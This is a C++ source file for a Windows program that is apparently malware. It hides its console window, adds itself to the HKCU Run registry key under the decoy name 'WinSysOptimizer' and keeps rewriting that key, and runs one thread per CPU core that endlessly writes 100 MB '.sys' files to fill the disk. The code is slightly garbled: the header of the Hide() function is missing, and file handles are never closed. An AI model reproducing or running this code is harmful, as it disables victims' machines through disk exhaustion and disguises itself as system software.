#include <windows.h>
#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <thread>
#include <filesystem> 

using namespace std;
namespace fs = std::filesystem;

    HWND hWnd = GetConsoleWindow();
    if (hWnd) ShowWindow(hWnd, SW_HIDE);
}
void EnsurePersistence() {
    char srPath[MAX_PATH];
    if (GetModuleFileNameA(NULL, srPath, MAX_PATH) == 0) return;

    HKEY hKey;
   if (RegCreateKeyExA(HKEY_CURRENT_USER, 
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
        0, NULL, REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        
        RegSetValueExA(hKey, "WinSysOptimizer", 0, REG_SZ, (const BYTE*)srPath, (DWORD)strlen(srPath) + 1);
        RegCloseKey(hKey);
    }
}

void ExhaustDisk(int threadID) {
    string folderPath = "C:\\Users\\Public\\SysCache_" + to_string(threadID) + "\\";
    
    try {
        fs::create_directories(folderPath);
    } catch (...) { return; }
    vector<char> buffer(1024 * 1024, 'X');
    int fileCount = 0;

    while (true) {
        fileCount++;
        string path = folderPath + to_string(fileCount) + ".sys";

        HANDLE hFile = CreateFileA(path.c_str(), GENERIC_WRITE, 0, NULL, 
                                   CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD written;
     
            for (int i = 0; i < 100; i++) {
                if (!WriteFile(hFile, buffer.data(), (DWORD)buffer.size(), &written, NULL)) break;
            }
        }
        Sleep(50); 
    }
}

int main() {
    HANDLE hMutex = CreateMutexA(NULL, FALSE, "Global\\8east2026_UniqueMutex");
    if (hMutex == NULL || GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    Hide();
    EnsurePersistence();
    unsigned int cores = thread::hardware_concurrency();
    if (cores == 0) cores = 1;
    vector<thread> workers;
    for (unsigned int i = 0; i < cores; i++) {
        workers.push_back(thread(ExhaustDisk, (int)i));
    }
    while (true) {
        EnsurePersistence();
        Sleep(300); 
    }
    for (auto& th : workers) {
        if (th.joinable()) th.join();
    }
    return 0;
}
